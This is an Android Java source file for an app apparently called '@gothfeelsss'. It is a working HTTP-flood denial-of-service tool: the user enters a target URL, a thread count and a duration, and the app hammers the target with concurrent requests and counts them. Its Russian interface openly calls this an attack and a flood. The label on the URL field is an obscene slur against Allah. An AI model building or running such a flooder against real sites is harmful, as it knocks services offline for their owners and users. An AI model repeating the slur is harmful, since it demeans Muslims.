package org.gothfeelsss;

import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicLong;

public class MainActivity extends AppCompatActivity {
    private EditText urlInput, threadsInput, timeInput;
    private Button startBtn;
    private TextView logView;
    private AtomicBoolean isRunning = new AtomicBoolean(false);
    private AtomicLong requestsCount = new AtomicLong(0);
    private ExecutorService pool;
    private Handler mainHandler = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.parseColor("#0A0A0A"));
        root.setPadding(48, 96, 48, 48);

        TextView title = new TextView(this);
        title.setText("@gothfeelsss");
        title.setTextColor(Color.WHITE);
        title.setTextSize(28);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 48);
        root.addView(title);

        LinearLayout panel = new LinearLayout(this);
        panel.setOrientation(LinearLayout.VERTICAL);
        panel.setPadding(36, 36, 36, 36);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#262626"));
        bg.setCornerRadius(44f);
        bg.setStroke(2, Color.parseColor("#33FFFFFF"));
        panel.setBackground(bg);
        root.addView(panel);

        TextView labelUrl = new TextView(this);
        labelUrl.setText("Аллах пидор");
        labelUrl.setTextColor(Color.parseColor("#CCCCCC"));
        labelUrl.setTextSize(16);
        panel.addView(labelUrl);

        urlInput = new EditText(this);
        urlInput.setHint("http://...");
        urlInput.setHintTextColor(Color.parseColor("#888888"));
        urlInput.setTextColor(Color.WHITE);
        urlInput.setBackgroundColor(Color.parseColor("#404040"));
        urlInput.setPadding(24, 24, 24, 24);
        panel.addView(urlInput);

        threadsInput = new EditText(this);
        threadsInput.setHint("Потоки (100-500)");
        threadsInput.setHintTextColor(Color.parseColor("#888888"));
        threadsInput.setTextColor(Color.WHITE);
        threadsInput.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);
        threadsInput.setBackgroundColor(Color.parseColor("#404040"));
        threadsInput.setPadding(24, 24, 24, 24);
        panel.addView(threadsInput);

        timeInput = new EditText(this);
        timeInput.setHint("Время (сек)");
        timeInput.setHintTextColor(Color.parseColor("#888888"));
        timeInput.setTextColor(Color.WHITE);
        timeInput.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);
        timeInput.setBackgroundColor(Color.parseColor("#404040"));
        timeInput.setPadding(24, 24, 24, 24);
        panel.addView(timeInput);

        startBtn = new Button(this);
        startBtn.setText("ТРАХНУТЬ");
        startBtn.setTextSize(22);
        startBtn.setTextColor(Color.BLACK);
        startBtn.setBackgroundColor(Color.parseColor("#D9D9D9"));
        startBtn.setPadding(0, 24, 0, 24);
        startBtn.setOnClickListener(v -> startFlood());
        panel.addView(startBtn);

        ScrollView scroll = new ScrollView(this);
        scroll.setLayoutParams(new LinearLayout.LayoutParams(
            LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));
        logView = new TextView(this);
        logView.setText("Готов");
        logView.setTextColor(Color.parseColor("#B3B3B3"));
        logView.setTextSize(14);
        scroll.addView(logView);
        root.addView(scroll);

        setContentView(root);
    }

    private void startFlood() {
        if (isRunning.get()) return;
        String url = urlInput.getText().toString().trim();
        if (url.isEmpty()) {
            logView.setText("URL пустой");
            return;
        }
        int threads = parseInt(threadsInput, 300);
        int time = parseInt(timeInput, 60);

        isRunning.set(true);
        requestsCount.set(0);
        startBtn.setText("ИДЁТ АТАКА");
        logView.setText("Флуд: " + url + "\nПотоки: " + threads + "\nВремя: " + time + "с");

        pool = Executors.newFixedThreadPool(threads);
        long endTime = System.currentTimeMillis() + (time * 1000L);

        for (int i = 0; i < threads; i++) {
            pool.execute(() -> {
                while (System.currentTimeMillis() < endTime && isRunning.get()) {
                    try {
                        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
                        conn.setRequestProperty("User-Agent", "Mozilla/5.0");
                        conn.setConnectTimeout(3000);
                        conn.setReadTimeout(3000);
                        conn.getResponseCode();
                        conn.disconnect();
                        requestsCount.incrementAndGet();
                    } catch (Exception ignored) {}
                }
            });
        }

        mainHandler.postDelayed(() -> {
            isRunning.set(false);
            if (pool != null) pool.shutdownNow();
            mainHandler.post(() -> {
                startBtn.setText("ТРАХНУТЬ");
                logView.setText("Готово\nЗапросов: " + requestsCount.get());
            });
        }, time * 1000L);
    }

    private int parseInt(EditText et, int def) {
        try {
            String s = et.getText().toString().trim();
            return s.isEmpty() ? def : Integer.parseInt(s);
        } catch (Exception e) {
            return def;
        }
    }
}
